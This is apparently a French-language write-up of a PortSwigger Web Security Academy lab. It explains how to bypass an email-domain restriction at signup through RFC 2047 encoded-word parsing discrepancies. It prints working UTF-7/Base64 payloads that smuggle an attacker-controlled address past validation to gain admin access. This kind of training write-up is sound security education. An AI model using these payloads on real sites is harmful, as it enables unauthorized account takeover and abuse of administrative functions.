---
icon: lightbulb
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Contournement des contrôles d’accès par parsing incohérent des adresses e-mail

### Bypassing access controls using email address parsing discrepancies

{% embed url="https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-bypassing-access-controls-using-email-address-parsing-discrepancies" %}

#### Description du laboratoire

Ce laboratoire met en place une validation des adresses e-mail afin d’empêcher l’inscription avec des domaines non autorisés.\
Cependant, une incohérence existe entre la logique de validation côté application et la bibliothèque utilisée pour interpréter réellement les adresses e-mail.

En exploitant cette différence de parsing, il est possible de s’inscrire avec une adresse e-mail externe tout en contournant la restriction sur le domaine autorisé, puis d’accéder aux fonctionnalités administrateur et de supprimer l’utilisateur **carlos**.

<figure><img src="../../.gitbook/assets/{A30B519C-BDA0-4443-9FDD-5282BFBEA35E}.png" alt=""><figcaption></figcaption></figure>

#### Contrainte sur l’inscription

Lors d’une tentative d’inscription avec une adresse classique comme :

```
test@jord4n.pro
```

L’application refuse l’enregistrement et indique que seules les adresses appartenant au domaine suivant sont autorisées :

```
ginandjuice.shop
```

<figure><img src="../../.gitbook/assets/{A5BD5BEB-EF19-4914-93F5-E61D00C9502C}.png" alt=""><figcaption></figcaption></figure>

Une inscription légitime avec ce domaine déclenche ensuite un e-mail de confirmation :

```
Please check your emails for your account registration link
```

<figure><img src="../../.gitbook/assets/{60489A7B-5F54-45E9-A387-952C9FE53DB8}.png" alt=""><figcaption></figcaption></figure>

Il est donc nécessaire de recevoir cet e-mail pour finaliser l’inscription.

{% embed url="https://portswigger.net/research/splitting-the-email-atom" %}

#### Origine de la vulnérabilité

<figure><img src="../../.gitbook/assets/image (194).png" alt=""><figcaption></figcaption></figure>

La faille repose sur l’utilisation d’un **Encoded-word** (RFC 2047), dont le format est le suivant :

```bash
=?<charset>?<encoding>?<encoded-text>?=
```

Ce mécanisme permet d’encoder certaines parties d’une adresse e-mail.

Le validateur applicatif rejette certains encodages, tandis que le parseur e-mail final les interprète correctement.

#### Blocage initial

Une tentative d’encodage simple en UTF-8 (quoted-printable) est bloquée par le WAF :

```bash
=?utf-8?q?=61=62=63?=@ginandjuice.shop
```

Réponse

```bash
Registration blocked for security reasons
```

<figure><img src="../../.gitbook/assets/{325666A1-4BCE-4A2E-9FE4-FB626AD43AE9}.png" alt=""><figcaption></figcaption></figure>

#### Technique de contournement

Pour contourner ce filtrage, l’encodage **UTF-7 avec Base64** est utilisé.

Principe :

* Encoder un caractère en UTF-16

{% embed url="https://gchq.github.io/CyberChef/#recipe=Encode_text(" %}

<figure><img src="../../.gitbook/assets/{6A6E4381-B010-4CA5-AC1A-F12DA40DA498}.png" alt=""><figcaption></figcaption></figure>

* Convertir ce résultat en Base64

{% embed url="https://gchq.github.io/CyberChef/#recipe=Encode_text(" %}

<figure><img src="../../.gitbook/assets/{AF647B10-FDF7-4366-A51A-81F8C1C9BA3A}.png" alt=""><figcaption></figcaption></figure>

* L’utiliser dans un Encoded-word UTF-7

Exemple d’encodage du caractère `a` :

* UTF-16 → Base64 : `AGE=`

Payload minimal fonctionnel :

```bash
=?utf-7?&AGE-=?=@ginandjuice.shop
```

Cette valeur est acceptée par la logique de validation.

<figure><img src="../../.gitbook/assets/{39966655-6720-4B2A-81DA-139FCC8A9824}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation complète avec une adresse contrôlée

Adresse de l’attaquant :

```bash
attacker@exploit-0ad8006c04c7300d8050fcb8013600a0.exploit-server.net
```

Construction du payload :

* `&AEA-` représente `@`
* `&ACA-` représente un espace, empêchant une interprétation stricte du domaine final

<figure><img src="../../.gitbook/assets/{5B9D15F5-8F74-45F9-B06F-B4482B9CD336}.png" alt=""><figcaption></figcaption></figure>

Payload final utilisé lors de l’inscription :

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash"><strong>=?utf-7?q?jordan&#x26;AEA-exploit-0ad8006c04c7300d8050fcb8013600a0.exploit-server.net&#x26;ACA-?=@ginandjuice.shop
</strong></code></pre>

<figure><img src="../../.gitbook/assets/{CE5D56A6-DCDF-48F9-A659-2663DA9DAD33}.png" alt="" width="563"><figcaption></figcaption></figure>

Adresse réellement interprétée par le serveur e-mail :

```bash
jordan@exploit-0ad8006c04c7300d8050fcb8013600a0.exploit-server.net @ginandjuice.shop
```

<figure><img src="../../.gitbook/assets/{DF3E8F90-B1D8-4847-8AAD-CE383A0B9E27}.png" alt=""><figcaption></figcaption></figure>

#### Résultat

* L’application valide l’adresse car elle se termine par `@ginandjuice.shop`

<figure><img src="../../.gitbook/assets/{5F863F7F-DE66-4C63-B07F-D8DEDD642BEA}.png" alt=""><figcaption></figcaption></figure>

* Le serveur de messagerie envoie l’e-mail à l’adresse contrôlée par l’attaquant
* Le lien de confirmation est reçu
* L’inscription est finalisée avec succès
* L’accès à l’application est obtenu
* Les actions administratives deviennent possibles, y compris la suppression de l’utilisateur **carlos**

<figure><img src="../../.gitbook/assets/{0F9E86D6-7510-45AB-A85D-39F085EA0BB1}.png" alt=""><figcaption></figcaption></figure>
